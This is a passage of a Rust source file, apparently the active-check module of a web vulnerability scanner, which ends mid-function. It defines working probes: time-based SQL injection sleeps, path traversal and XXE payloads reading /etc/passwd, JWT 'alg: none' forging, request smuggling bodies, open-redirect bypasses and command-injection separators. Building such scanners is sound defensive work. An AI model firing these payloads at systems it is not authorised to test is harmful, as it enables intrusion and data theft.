//! Active checks (ADR 0019). Each check sends probes into one parameter of
//! a captured request and reports only what meets its written standard,
//! usually by sending a second, different probe that must behave as
//! predicted.

use std::collections::{HashMap, HashSet, VecDeque};
use std::sync::atomic::{AtomicU64, Ordering};
use std::sync::{Arc, LazyLock};

use krypton_domain::{
    CallbackProbe, Confidence, Evidence, ExchangeId, JobResult, Severity, Sighting,
};
use krypton_http_model::{find_head_end, fix_content_length};
use krypton_storage::Store;
use regex::Regex;
use time::OffsetDateTime;
use tracing::warn;
use url::Url;

use super::callbacks::CallbackTarget;
use super::passive::{response_text, sql_error};
use crate::jobs::{Inspector, JobWork, Planned};
use crate::sitemap::{header_values, path_template, split_message};

/// Every check, by id.
pub const CHECKS: &[&str] = &[
    "reflected-xss",
    "sql-injection-error",
    "sql-injection-boolean",
    "sql-injection-time",
    "path-traversal",
    "open-redirect",
    "template-injection",
    "command-injection",
    "ssrf",
    "command-injection-blind",
    "stored-xss",
    "stored-template-injection",
    "xxe",
    "jwt-signature",
    "host-header-injection",
    "web-cache-poisoning",
    "oauth-redirect-uri",
    "request-smuggling",
];

/// Checks that need a callback server (ADR 0020).
pub const BLIND: &[&str] = &["ssrf", "command-injection-blind"];

/// Where the redirect probe points. `.invalid` never resolves.
const REDIRECT_HOST: &str = "krypton-redirect.invalid";

pub(crate) static REDIRECT_PARAM: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(r"(?i)url|redirect|next|return|goto|dest|continue|target|callback|forward")
        .expect("pattern")
});
pub(crate) static URL_PARAM: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(
        r"(?i)url|uri|link|src|source|dest|redirect|callback|webhook|feed|host|site|domain|image|img|proxy|fetch|load|endpoint|server",
    )
    .expect("pattern")
});
pub(crate) static FILE_PARAM: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(r"(?i)file|path|page|template|doc|include|folder|dir|download|load")
        .expect("pattern")
});

/// Text that only a file read can produce.
const FILE_SIGNS: &[(&str, &str)] = &[
    ("root:x:0:0:", "/etc/passwd"),
    ("; for 16-bit app support", "win.ini"),
];

const TRAVERSALS: &[&str] = &[
    "../../../../../../../../etc/passwd",
    "..%2f..%2f..%2f..%2f..%2f..%2f..%2f..%2fetc%2fpasswd",
    "....//....//....//....//....//....//etc/passwd",
    "/etc/passwd",
    "..\\..\\..\\..\\..\\..\\windows\\win.ini",
];

/// Template syntaxes, written with `A` and `B` for the two numbers.
const TEMPLATES: &[&str] = &["{{A*B}}", "${A*B}", "<%= A*B %>", "#{A*B}"];

/// Delay probes for time-based SQL injection, written with `{o}` for the
/// captured value and `{n}` for seconds: the database, the probe, and
/// whether it is only for values that look like numbers.
const SLEEPS: &[(&str, &str, bool)] = &[
    (
        "MySQL",
        "{o}' AND 1=(SELECT 1 FROM (SELECT SLEEP({n}))k)-- -",
        false,
    ),
    (
        "PostgreSQL",
        "{o}'||(SELECT '' FROM pg_sleep({n}))||'",
        false,
    ),
    ("SQL Server", "{o}';WAITFOR DELAY '0:0:{n}'-- -", false),
    (
        "Oracle",
        "{o}'||DBMS_PIPE.RECEIVE_MESSAGE('k',{n})||'",
        false,
    ),
    (
        "MySQL",
        "{o} AND 1=(SELECT 1 FROM (SELECT SLEEP({n}))k)",
        true,
    ),
    (
        "PostgreSQL",
        "{o} AND 1=(SELECT 1 FROM pg_sleep({n}))",
        true,
    ),
    ("SQL Server", "{o};WAITFOR DELAY '0:0:{n}'-- -", true),
];

/// The delays a time-based probe asks for, in seconds, in order: the
/// first finds a slow answer, the second (no delay) shows the page is not
/// always slow, and the third must take at least its own longer delay.
const DELAYS: [u64; 3] = [5, 0, 10];

/// Cookies that analytics and CDNs set, which are not worth testing.
const SKIPPED_COOKIES: &[&str] = &[
    "_ga", "_gid", "_gat", "__utm", "_fbp", "__cf", "cf_", "_hj", "ajs_",
];

/// Request headers tested as parameters when present.
const TESTED_HEADERS: &[&str] = &["user-agent", "referer", "x-forwarded-for"];

/// Most cookies tested per request.
const MAX_COOKIE_POINTS: usize = 5;

/// Most values tested in one JSON body, and how deep to look.
const MAX_JSON_POINTS: usize = 20;
const MAX_JSON_DEPTH: usize = 4;

/// After the probes, requests that change data are given one stored probe
/// per parameter and pages are fetched again to see where they show up.
/// These bound that.
const MAX_STORE_POINTS: usize = 100;
const MAX_REVISITS: usize = 150;

/// Pages never fetched again: they end the session or are not pages.
static NOT_REVISITED: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(r"(?i)log-?out|sign-?out|\.(js|css|png|jpe?g|gif|svg|ico|woff2?|ttf|map)(\?|$)")
        .expect("pattern")
});

/// Where the Host header probe points. `.invalid` never resolves.
const HOST_PROBE: &str = "krypton-host.invalid";

/// Headers caches often leave out of their key, tried for web cache
/// poisoning.
const UNKEYED_HEADERS: &[&str] = &["X-Forwarded-Host", "X-Host", "X-Forwarded-Server"];

/// Response headers that show a cache in front of the application.
const CACHE_SIGNS: &[&str] = &[
    "age",
    "x-cache",
    "cf-cache-status",
    "x-varnish",
    "x-cache-hits",
    "x-served-by",
    "x-proxy-cache",
    "akamai-cache-status",
    "fastly-debug-digest",
];

/// Request smuggling probes: the name of the disagreement, the
/// Transfer-Encoding header line, the Content-Length, and the body. Each
/// is built so a front end and back end that read the body differently
/// leave the back end waiting for bytes that never come. CL.TE comes
/// first: sending the TE.CL probe to a CL.TE system can upset other
/// users' requests, so it is only sent when the CL.TE ones were quick.
const SMUGGLES: &[(&str, &str, usize, &str)] = &[
    ("CL.TE", "Transfer-Encoding: chunked", 4, "1\r\nA\r\nX"),
    ("CL.TE", "Transfer-Encoding:\tchunked", 4, "1\r\nA\r\nX"),
    ("TE.CL", "Transfer-Encoding: chunked", 6, "0\r\n\r\nX"),
];

/// A response this slow, or one that never came, counts as a back end
/// left waiting.
const SLOW_MS: u64 = 5000;
/// The control request must be this quick for the slowness to mean
/// anything.
const QUICK_MS: u64 = 2000;

/// Files an external XML entity is pointed at.
const XXE_FILES: &[&str] = &["file:///etc/passwd", "file:///c:/windows/win.ini"];

/// A leaf element and its text. The closing name is compared in code.
static XML_LEAF: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(r"<([A-Za-z_][\w.:-]*)(\s[^<>]*)?>([^<>]*)</([A-Za-z_][\w.:-]*)\s*>")
        .expect("pattern")
});

/// Most XML elements tested in one body.
const MAX_XML_POINTS: usize = 20;

/// A JSON Web Token.
static JWT: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(r"eyJ[A-Za-z0-9_-]+\.[A-Za-z0-9_-]+\.[A-Za-z0-9_-]*").expect("pattern")
});

/// `{"alg":"none","typ":"JWT"}`, encoded.
const NONE_HEADER: &str = "eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0";

/// Requests per host whose token is tested.
const MAX_JWT_REQUESTS: u8 = 3;

/// Shell separators for command injection.
const SHELLS: &[&str] = &[";", "|", "&&", "\n"];

/// Ways in for blind command injection. `$(` and a backtick wrap the
/// command; the rest come before it.
const BLIND_SHELLS: &[&str] = &[";", "|", "&&", "\n", "$(", "`"];

/// Where in a request a value sits.
#[derive(Debug, Clone, PartialEq, Eq, Hash)]
enum Place {
    Query,
    Form,
    /// A string or number in a JSON body, by its keys and indexes.
    Json(Vec<JsonKey>),
    /// A segment of the URL path, counted from 1 among the non-empty ones.
    Path(usize),
    Cookie,
    Header,
    /// The text of an XML element, counted from 1 among the leaves.
    Xml(usize),
}

#[derive(Debug, Clone, PartialEq, Eq, Hash)]
enum JsonKey {
    Field(String),
    Index(usize),
}

impl Place {
    fn as_str(&self) -> &'static str {
        match self {
            Place::Query => "query",
            Place::Form => "body",
            Place::Json(_) => "JSON",
            Place::Path(_) => "path",
            Place::Cookie => "cookie",
            Place::Header => "header",
            Place::Xml(_) => "XML",
        }
    }

    /// A cookie or header: another site cannot set it in a victim's
    /// browser, so only checks of what the server does with it apply.
    fn server_side(&self) -> bool {
        matches!(self, Place::Cookie | Place::Header)
    }
}

/// `user.tags[0]` for a path of keys.
fn json_name(path: &[JsonKey]) -> String {
    let mut name = String::new();
    for key in path {
        match key {
            JsonKey::Field(field) if name.is_empty() => name.push_str(field),
            JsonKey::Field(field) => {
                name.push('.');
                name.push_str(field);
            }
            JsonKey::Index(i) => name.push_str(&format!("[{i}]")),
        }
    }
    name
}

/// The strings and numbers in a JSON value; of an array, only the first
/// item, since the rest usually have the same shape.
fn json_points(value: &serde_json::Value, path: &mut Vec<JsonKey>, out: &mut Vec<Point>) {
    if out.len() >= MAX_JSON_POINTS {
        return;
    }
    let leaf = match value {
        serde_json::Value::Object(map) if path.len() < MAX_JSON_DEPTH => {
            for (key, item) in map {
                path.push(JsonKey::Field(key.clone()));
                json_points(item, path, out);
                path.pop();
            }
            return;
        }
        serde_json::Value::Array(items) if path.len() < MAX_JSON_DEPTH => {
            if let Some(item) = items.first() {
                path.push(JsonKey::Index(0));
                json_points(item, path, out);
                path.pop();
            }
            return;
        }
        serde_json::Value::String(s) => s.clone(),
        serde_json::Value::Number(n) => n.to_string(),
        _ => return,
    };
    if !path.is_empty() {
        out.push(Point {
            place: Place::Json(path.clone()),
            name: json_name(path),
            value: leaf,
        });
    }
}

/// The value at a path of keys, to change it.
fn json_slot<'a>(
    value: &'a mut serde_json::Value,
    path: &[JsonKey],
) -> Option<&'a mut serde_json::Value> {
    let mut at = value;
    for key in path {
        at = match key {
            JsonKey::Field(field) => at.as_object_mut()?.get_mut(field)?,
            JsonKey::Index(i) => at.as_array_mut()?.get_mut(*i)?,
        };
    }
    Some(at)
}

/// The leaf elements of an XML body: those whose text holds no other
/// element.
fn xml_leaves(body: &str) -> Vec<regex::Captures<'_>> {
    XML_LEAF
        .captures_iter(body)
        .filter(|c| c.get(1).map(|m| m.as_str()) == c.get(4).map(|m| m.as_str()))
        .take(MAX_XML_POINTS)
        .collect()
}

fn xml_unescape(text: &str) -> String {
    text.replace("&lt;", "<")
        .replace("&gt;", ">")
        .replace("&quot;", "\"")
        .replace("&apos;", "'")
        .replace("&amp;", "&")
}

fn xml_escape(text: &str) -> String {
    text.replace('&', "&amp;")
        .replace('<', "&lt;")
        .replace('>', "&gt;")
}

/// The body with the text of leaf `n` (from 1) replaced, written as is.
fn replace_leaf(body: &str, n: usize, text: &str) -> Option<String> {
    let leaf = xml_leaves(body).into_iter().nth(n.checked_sub(1)?)?;
    let range = leaf.get(3)?.range();
    Some(format!(
        "{}{text}{}",
        &body[..range.start],
        &body[range.end..]
    ))
}

/// The body with an external entity declared and used in leaf `n`.
fn with_entity(body: &str, n: usize, system: &str) -> Option<String> {
    if body.contains("<!DOCTYPE") {
        return None;
    }
    let used = replace_leaf(body, n, "&kxe;")?;
    let start = if used.trim_start().starts_with("<?xml") {
        used.find("?>")? + 2
    } else {
        0
    };
    let root = Regex::new(r"<([A-Za-z_][\w.:-]*)")
        .ok()?
        .captures(&used[start..])?
        .get(1)?
        .as_str()
        .to_string();
    Some(format!(
        "{}<!DOCTYPE {root} [<!ENTITY kxe SYSTEM \"{system}\">]>{}",
        &used[..start],
        &used[start..]
    ))
}

/// The request with its body replaced, Content-Length fixed.
fn with_body(request: &[u8], body: &str) -> Vec<u8> {
    let head_end = find_head_end(request).unwrap_or(request.len());
    let mut out = request[..head_end].to_vec();
    out.extend_from_slice(body.as_bytes());
    fix_content_length(&out).unwrap_or(out)
}

/// Escapes what a cookie value cannot hold. Quotes and angle brackets are
/// left as they are, as browsers and servers pass them through.
fn encode_cookie(value: &str) -> String {
    value
        .bytes()
        .map(|b| match b {
            b';' | b',' | b' ' | b'"' | b'\\' | b'%' | 0..=0x1f | 0x7f..=0xff => {
                format!("%{b:02X}")
            }
            _ => (b as char).to_string(),
        })
        .collect()
}

/// The request with the first header named `header` that `edit` accepts
/// rewritten. `edit` gets the value and returns the new one, or `None` to
/// leave the line alone.
fn rewrite_header(request: &[u8], header: &str, edit: impl Fn(&str) -> Option<String>) -> Vec<u8> {
    let head_end = find_head_end(request).unwrap_or(request.len());
    let (head, body) = request.split_at(head_end);
    let text = String::from_utf8_lossy(head);
    let mut done = false;
    let mut out = String::with_capacity(text.len() + 64);
    for (i, line) in text.split_inclusive('\n').enumerate() {
        let edited = (i > 0 && !done)
            .then(|| line.split_once(':'))
            .flatten()
            .filter(|(name, _)| name.trim().eq_ignore_ascii_case(header))
            .and_then(|(name, value)| edit(value.trim()).map(|v| (name, v)));
        match edited {
            Some((name, value)) => {
                let ending = if line.ends_with("\r\n") { "\r\n" } else { "\n" };
                out.push_str(&format!("{name}: {value}{ending}"));
                done = true;
            }
            None => out.push_str(line),
        }
    }
    let mut bytes = out.into_bytes();
    bytes.extend_from_slice(body);
    bytes
}

/// Where a request carries a JSON Web Token: the Authorization header,
/// or else the first cookie holding one.
fn jwt_point(request: &[u8]) -> Option<Point> {
    let head_end = find_head_end(request).unwrap_or(request.len());
    let head = String::from_utf8_lossy(&request[..head_end]);
    let mut cookie = None;
    for line in head.lines().skip(1) {
        let Some((name, value)) = line.split_once(':') else {
            continue;
        };
        let (name, value) = (name.trim(), value.trim());
        if name.eq_ignore_ascii_case("authorization") && JWT.is_match(value) {
            return Some(Point {
                place: Place::Header,
                name: name.to_string(),
                value: value.to_string(),
            });
        }
        if cookie.is_none() && name.eq_ignore_ascii_case("cookie") {
            cookie = value.split(';').find_map(|pair| {
                let (key, value) = pair.split_once('=')?;
                JWT.is_match(value).then(|| Point {
                    place: Place::Cookie,
                    name: key.trim().to_string(),
                    value: value.trim().to_string(),
                })
            });
        }
    }
    cookie
}

/// Cookies and the tested headers of a request head.
fn header_points(head: &str) -> Vec<Point> {
    let mut out = Vec::new();
    let mut cookies = 0;
    for line in head.lines().skip(1) {
        let Some((name, value)) = line.split_once(':') else {
            continue;
        };
        let (name, value) = (name.trim(), value.trim());
        if name.eq_ignore_ascii_case("cookie") {
            for pair in value.split(';') {
                let Some((key, value)) = pair.split_once('=') else {
                    continue;
                };
                let key = key.trim();
                if key.is_empty()
                    || cookies >= MAX_COOKIE_POINTS
                    || SKIPPED_COOKIES.iter().any(|p| key.starts_with(p))
                {
                    continue;
                }
                cookies += 1;
                out.push(Point {
                    place: Place::Cookie,
                    name: key.to_string(),
                    value: value.trim().to_string(),
                });
            }
        } else if TESTED_HEADERS.contains(&name.to_ascii_lowercase().as_str()) {
            out.push(Point {
                place: Place::Header,
                name: name.to_string(),
                value: value.to_string(),
            });
        }
    }
    out
}

/// Most path segments tested per request.
const MAX_PATH_POINTS: usize = 3;

/// Percent-encodes everything in a path segment but unreserved characters.
fn encode_segment(value: &str) -> String {
    value
        .bytes()
        .map(|b| {
            if b.is_ascii_alphanumeric() || matches!(b, b'-' | b'.' | b'_' | b'~') {
                (b as char).to_string()
            } else {
                format!("%{b:02X}")
            }
        })
        .collect()
}

/// The path segments worth testing: never the first (usually a fixed
/// prefix) or one that names a file; identifiers first, then from the
/// end, which is where REST APIs put names and ids.
fn path_points(path: &str) -> Vec<Point> {
    let segments: Vec<&str> = path.split('/').filter(|s| !s.is_empty()).collect();
    let mut chosen: Vec<usize> = Vec::new();
    let candidate = |i: usize| i > 0 && !segments[i].contains('.');
    for (i, segment) in segments.iter().enumerate() {
        if candidate(i) && path_template(&format!("/{segment}")) != format!("/{segment}") {
            chosen.push(i);
        }
    }
    for i in (0..segments.len()).rev() {
        if candidate(i) && !chosen.contains(&i) {
            chosen.push(i);
        }
    }
    chosen.truncate(MAX_PATH_POINTS);
    chosen
        .into_iter()
        .map(|i| Point {
            place: Place::Path(i + 1),
            name: format!("segment {}", i + 1),
            value: url::form_urlencoded::parse(format!("v={}", segments[i]).as_bytes())
                .next()
                .map(|(_, v)| v.into_owned())
                .unwrap_or_else(|| segments[i].to_string()),
        })
        .collect()
}

/// One parameter that can take a probe.
#[derive(Debug, Clone)]
struct Point {
    place: Place,
    name: String,
    value: String,
}

/// A captured request being tested.
struct Base {
    exchange: ExchangeId,
    target: String,
    request: Vec<u8>,
    host: String,
    location: String,
    baseline_status: Option<u16>,
    baseline: String,
    /// The captured response came through a cache, or says it may be
    /// cached.
    cached: bool,
}

/// What a probe is for, and what has been seen so far.
#[derive(Debug, Clone)]
enum Step {
    Xss {
        marker: String,
    },
    SqlQuote,
    /// `'` broke the request without a database message; `''` should
    /// not, and `'''` should again.
    QuoteEven {
        first: ExchangeId,
    },
    QuoteOdd {
        first: ExchangeId,
        even: Option<ExchangeId>,
    },
    SqlEscaped {
        error: String,
        first: ExchangeId,
    },
    BoolTrue {
        round: u8,
        numeric: bool,
    },
    BoolFalse {
        round: u8,
        numeric: bool,
        true_len: usize,
    },
    Traversal {
        index: usize,
    },
    /// One of the addresses `redirect_value` makes.
    Redirect {
        variant: usize,
    },
    /// A delay probe; `phase` indexes `DELAYS`, and the durations seen so
    /// far are kept for the next phase and the evidence.
    Sleep {
        payload: usize,
        phase: usize,
        slow_ms: u64,
        quick_ms: u64,
    },
    /// After the probes: a value left in a request that changes data, to be
    /// looked for on other pages by `key`, the text that shows it.
    Store {
        key: String,
        value: String,
    },
    /// A page fetched again, unchanged, to find stored values in it.
    Revisit,
    /// An external entity pointed at `XXE_FILES[index]`.
    Xxe {
        index: usize,
    },
    Jwt(JwtStep),
    /// `X-Forwarded-Host` set to `HOST_PROBE`.
    HostHeader,
    /// An unkeyed header set to `HOST_PROBE` on a URL made unique with
    /// `buster`, then the same URL without the header: if the value is
    /// still there, a cache kept the poisoned answer.
    CachePoison {
        buster: String,
        phase: u8,
    },
    /// `SMUGGLES[variant]`; phase 0 is the probe, 1 a well-formed control
    /// that must be quick, 2 the probe again.
    Smuggle {
        variant: usize,
        phase: u8,
        first_ms: u64,
    },
    Template {
        syntax: &'static str,
        round: u8,
        first: Option<ExchangeId>,
    },
    Command {
        separator: &'static str,
        round: u8,
        first: Option<ExchangeId>,
    },
    /// A probe that only a callback can confirm. `separator` is empty for
    /// server-side request forgery.
    Blind {
        id: String,
        separator: &'static str,
    },
}

/// The token probes, in the order they are sent.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum JwtStep {
    /// The signature changed.
    BadSignature,
    /// `alg: none` and no signature.
    NoneAlg,
    /// Something that is not a token at all, to show the request needs
    /// one. `none` says which changed token was accepted, and `accepted`
    /// the exchange that showed it.
    Garbage {
        none: bool,
        accepted: Option<ExchangeId>,
    },
}

struct Probe {
    base: Arc<Base>,
    point: Point,
    check: &'static str,
    step: Step,
}

pub(crate) struct ScanWork {
    store: Arc<Store>,
    token: String,
    queue: VecDeque<(u64, Probe)>,
    waiting: HashMap<u64, Probe>,
    next_id: u64,
    /// (check, exchange, place and name) already reported.
    reported: HashSet<(String, ExchangeId, String)>,
    role: Option<String>,
    sent: u64,
    callbacks: Option<CallbackTarget>,
    /// Probes sent with callback ids.
    blind_sent: Arc<AtomicU64>,
    checks: HashSet<&'static str>,
    /// Cookies and headers already planned, by host and name: they are
    /// usually read the same way on every page, so each is tested once.
    shared_points: HashSet<(String, String)>,
    /// Pages fetched again after the probes, and their request lines.
    revisits: Vec<Arc<Base>>,
    revisit_lines: HashSet<String>,
    /// Parameters of requests that change data.
    stores: Vec<(Arc<Base>, Point)>,
    /// Values left by probes, by the text that shows them on a page.
    left: HashMap<String, Left>,
    /// Template answers looked for in the current round.
    answers: Vec<String>,
    /// 0 while probing; then stored probes and revisits take turns.
    stage: usize,
    stored: u64,
    marker: Regex,
    /// Requests per host whose token has been tested.
    jwt_requests: HashMap<String, u8>,
    /// Hosts already reported for the Host header.
    host_header_hosts: HashSet<String>,
    /// Hosts whose cache has been poisoned, and origins tried for
    /// smuggling.
    cache_hosts: HashSet<String>,
    smuggle_origins: HashSet<String>,
}

/// A value a probe left, and where.
struct Left {
    base: Arc<Base>,
    point: Point,
    value: String,
    exchange: Option<ExchangeId>,
}

/// The redirect probes: the plain one, then ways around checks that only
/// look at how the address starts or what it contains. The last three
/// need the captured value to be an address.
const REDIRECTS: usize = 6;

fn redirect_value(original: &str, variant: usize) -> Option<String> {
    let host = Url::parse(original)
        .ok()
        .and_then(|u| u.host_str().map(str::to_string));
    match variant {
        0 => Some(format!("https://{REDIRECT_HOST}/")),
        1 => Some(format!("//{REDIRECT_HOST}/")),
        2 => Some(format!("/\\{REDIRECT_HOST}/")),
        3 => host.map(|_| format!("https://{REDIRECT_HOST}/?{original}")),
        4 => host.map(|h| format!("https://{h}@{REDIRECT_HOST}/")),
        5 => host.map(|h| format!("https://{h}.{REDIRECT_HOST}/")),
        _ => None,
    }
}

/// Whether `number` is in `text` with no digit on either side.
fn contains_number(text: &str, number: &str) -> bool {
    text.match_indices(number).any(|(i, _)| {
        let before = text[..i].chars().next_back();
        let after = text[i + number.len()..].chars().next();
        !before.is_some_and(|c| c.is_ascii_digit()) && !after.is_some_and(|c| c.is_ascii_digit())
    })
}

fn encode(value: &str) -> String {
    url::form_urlencoded::byte_serialize(value.as_bytes()).collect()
}

/// Splits `a=1&b=2` into pairs, decoded.
fn pairs(text: &str) -> Vec<(String, String)> {
    url::form_urlencoded::parse(text.as_bytes())
        .map(|(k, v)| (k.into_owned(), v.into_owned()))
        .collect()
}

/// `a=1&b=2` with `name`'s first value replaced. Other pairs keep their
/// bytes as written.
fn replace_pair(text: &str, name: &str, value: &str) -> String {
    let mut done = false;
    text.split('&')
        .map(|pair| {
            let key = pair.split('=').next().unwrap_or_default();
            let decoded: String = url::form_urlencoded::parse(key.as_bytes())
                .map(|(k, _)| k.into_owned())
                .next()
                .unwrap_or_default();
            if !done && decoded == name {
                done = true;
                format!("{key}={}", encode(value))
            } else {
                pair.to_string()
            }
        })
        .collect::<Vec<_>>()
        .join("&")
}

fn media(head: &[u8]) -> String {
    let (headers, _) = split_message(head);
    header_values(headers, "content-type")
        .next()
        .unwrap_or_default()
        .to_ascii_lowercase()
}

fn points(request: &[u8]) -> Vec<Point> {
    let head_end = find_head_end(request).unwrap_or(request.len());
    let (head, body) = request.split_at(head_end);
    let line = String::from_utf8_lossy(head.split(|&b| b == b'\n').next().unwrap_or_default())
        .into_owned();
    let mut out = Vec::new();
    if let Some(target) = line.split_whitespace().nth(1) {
        // An absolute-form target carries the origin before the path.
        let path = match target.split_once("://") {
            Some((_, rest)) => rest.find('/').map_or("/", |i| &rest[i..]),
            None => target,
        };
        let path = path.split('?').next().unwrap_or_default();
        out.extend(path_points(path));
    }
    if let Some(query) = line
        .split_whitespace()
        .nth(1)
        .and_then(|t| t.split_once('?'))
        .map(|(_, q)| q.to_string())
    {
        for (name, value) in pairs(&query) {
            out.push(Point {
                place: Place::Query,
                name,
                value,
            });
        }
    }
    let media = media(head);
    let body = String::from_utf8_lossy(body);
    if media.contains("x-www-form-urlencoded") {
        for (name, value) in pairs(&body) {
            out.push(Point {
                place: Place::Form,
                name,
                value,
            });
        }
    } else if media.contains("json")
        && let Ok(value) = serde_json::from_str::<serde_json::Value>(&body)
    {
        json_points(&value, &mut Vec::new(), &mut out);
    } else if media.contains("xml") {
        for (i, leaf) in xml_leaves(&body).iter().enumerate() {
            out.push(Point {
                place: Place::Xml(i + 1),
                name: leaf.get(1).map_or("", |m| m.as_str()).to_string(),
                value: xml_unescape(leaf.get(3).map_or("", |m| m.as_str())),
            });
        }
    }
    out.extend(header_points(&String::from_utf8_lossy(head)));
    let mut seen = HashSet::new();
    out.retain(|p| seen.insert((p.place.clone(), p.name.clone())));
    out
}

/// The request with one point's value replaced.
fn inject(request: &[u8], point: &Point, value: &str) -> Vec<u8> {
    let head_end = find_head_end(request).unwrap_or(request.len());
    let (head, body) = request.split_at(head_end);
    match point.place {
        Place::Path(n) => {
            let text = String::from_utf8_lossy(head);
            let line_end = text.find('\n').map_or(text.len(), |i| i + 1);
            let (line, rest) = text.split_at(line_end);
            let mut parts: Vec<String> = line.trim_end().split(' ').map(str::to_string).collect();
            if let Some(target) = parts.get_mut(1) {
                let (origin, path_and_query) = match target.split_once("://") {
                    Some((scheme, rest)) => {
                        let at = rest.find('/').unwrap_or(rest.len());
                        (
                            format!("{scheme}://{}", &rest[..at]),
                            rest[at..].to_string(),
                        )
                    }
                    None => (String::new(), target.clone()),
                };
                let (path, query) = match path_and_query.split_once('?') {
                    Some((p, q)) => (p.to_string(), format!("?{q}")),
                    None => (path_and_query, String::new()),
                };
                let mut seen = 0;
                let rebuilt: Vec<String> = path
                    .split('/')
                    .map(|segment| {
                        if segment.is_empty() {
                            return String::new();
                        }
                        seen += 1;
                        if seen == n {
                            encode_segment(value)
                        } else {
                            segment.to_string()
                        }
                    })
                    .collect();
                *target = format!("{origin}{}{query}", rebuilt.join("/"));
            }
            let ending = if line.ends_with("\r\n") { "\r\n" } else { "\n" };
            let mut out = format!("{}{ending}{rest}", parts.join(" ")).into_bytes();
            out.extend_from_slice(body);
            out
        }
        Place::Query => {
            let text = String::from_utf8_lossy(head);
            let line_end = text.find('\n').map_or(text.len(), |i| i + 1);
            let (line, rest) = text.split_at(line_end);
            let mut parts: Vec<String> = line.trim_end().split(' ').map(str::to_string).collect();
            if let Some(target) = parts.get_mut(1)
                && let Some((path, query)) = target.split_once('?')
            {
                *target = format!("{path}?{}", replace_pair(query, &point.name, value));
            }
            let ending = if line.ends_with("\r\n") { "\r\n" } else { "\n" };
            let mut out = format!("{}{ending}{rest}", parts.join(" ")).into_bytes();
            out.extend_from_slice(body);
            out
        }
        Place::Form => {
            let body = replace_pair(&String::from_utf8_lossy(body), &point.name, value);
            let mut out = head.to_vec();
            out.extend_from_slice(body.as_bytes());
            fix_content_length(&out).unwrap_or(out)
        }
        Place::Json(ref path) => {
            let Ok(mut json) = serde_json::from_slice::<serde_json::Value>(body) else {
                return request.to_vec();
            };
            let Some(slot) = json_slot(&mut json, path) else {
                return request.to_vec();
            };
            *slot = serde_json::Value::String(value.to_string());
            let mut out = head.to_vec();
            out.extend_from_slice(json.to_string().as_bytes());
            fix_content_length(&out).unwrap_or(out)
        }
        Place::Cookie => rewrite_header(request, "cookie", |cookies| {
            let mut found = false;
            let pairs: Vec<String> = cookies
                .split(';')
                .map(|pair| {
                    let pair = pair.trim();
                    match pair.split_once('=') {
                        Some((key, _)) if !found && key.trim() == point.name => {
                            found = true;
                            format!("{}={}", key.trim(), encode_cookie(value))
                        }
                        _ => pair.to_string(),
                    }
                })
                .collect();
            found.then(|| pairs.join("; "))
        }),
        Place::Header => {
            let out = rewrite_header(request, &point.name, |_| Some(value.to_string()));
            if out != request {
                return out;
            }
            // A header the request did not have goes after the start line.
            let line_end = request
                .iter()
                .position(|&b| b == b'\n')
                .map_or(request.len(), |i| i + 1);
            let ending = if request[..line_end].ends_with(b"\r\n") {
                "\r\n"
            } else {
                "\n"
            };
            let mut out = request[..line_end].to_vec();
            out.extend_from_slice(format!("{}: {value}{ending}", point.name).as_bytes());
            out.extend_from_slice(&request[line_end..]);
            out
        }
        Place::Xml(n) => {
            let text = String::from_utf8_lossy(body);
            match replace_leaf(&text, n, &xml_escape(value)) {
                Some(body) => with_body(request, &body),
                None => request.to_vec(),
            }
        }
    }
}

fn status_of(response: &[u8]) -> Option<u16> {
    let line = response.split(|&b| b == b'\n').next()?;
    String::from_utf8_lossy(line)
        .split_whitespace()
        .nth(1)?
        .parse()
        .ok()
}

fn server_error(status: Option<u16>) -> bool {
    status.is_some_and(|s| s >= 500)
}

/// Same status and a body within 2% of the length.
fn alike(status_a: Option<u16>, len_a: usize, status_b: Option<u16>, len_b: usize) -> bool {
    let (a, b) = (len_a.max(1), len_b.max(1));
    status_a == status_b && (a.abs_diff(b) as f64 / a.max(b) as f64) <= 0.02
}

/// The text around a match, for evidence.
fn around(text: &str, needle: &str) -> String {
    match text.find(needle) {
        Some(i) => {
            let start = text[..i].char_indices().rev().nth(60).map_or(0, |(j, _)| j);
            let end = (i + needle.len() + 60).min(text.len());
            let end = (end..=text.len())
                .find(|&e| text.is_char_boundary(e))
                .unwrap_or(text.len());
            text[start..end].to_string()
        }
        None => needle.to_string(),
    }
}

/// Numbers for template and command probes: the first round multiplies by
/// 191, the second by 293, so each round has its own answer.
fn product(round: u8) -> (u32, u32, u32) {
    let b = if round == 0 { 191 } else { 293 };
    (7, b, 7 * b)
}

impl ScanWork {
    pub(crate) fn new(
        store: Arc<Store>,
        role: Option<String>,
        callbacks: Option<CallbackTarget>,
    ) -> Self {
        let token = uuid::Uuid::new_v4().simple().to_string()[..8].to_string();
        Self {
            store,
            queue: VecDeque::new(),
            waiting: HashMap::new(),
            next_id: 0,
            reported: HashSet::new(),
            role,
            sent: 0,
            callbacks,
            blind_sent: Arc::new(AtomicU64::new(0)),
            checks: HashSet::new(),
            shared_points: HashSet::new(),
            revisits: Vec::new(),
            revisit_lines: HashSet::new(),
            stores: Vec::new(),
            left: HashMap::new(),
            answers: Vec::new(),
            stage: 0,
            stored: 0,
            marker: Regex::new(&format!("kr{token}s?[0-9]+<x")).expect("pattern"),
            jwt_requests: HashMap::new(),
            host_header_hosts: HashSet::new(),
            cache_hosts: HashSet::new(),
            smuggle_origins: HashSet::new(),
            token,
        }
    }

    /// Counts the probes sent with callback ids.
    pub(crate) fn blind_counter(&self) -> Arc<AtomicU64> {
        Arc::clone(&self.blind_sent)
    }

    fn push(&mut self, probe: Probe) {
        let id = self.next_id;
        self.next_id += 1;
        self.queue.push_back((id, probe));
    }

    fn follow(&mut self, probe: &Probe, step: Step) {
        self.push(Probe {
            base: Arc::clone(&probe.base),
            point: probe.point.clone(),
            check: probe.check,
            step,
        });
    }

    /// Queues the first probes of every chosen check for one request.
    /// Returns how many points it found.
    #[allow(clippy::too_many_arguments)]
    pub(crate) fn add(
        &mut self,
        exchange: ExchangeId,
        url: &str,
        method: &str,
        request: Vec<u8>,
        baseline: Option<&[u8]>,
        checks: &HashSet<&'static str>,
    ) -> usize {
        let Ok(parsed) = Url::parse(url) else {
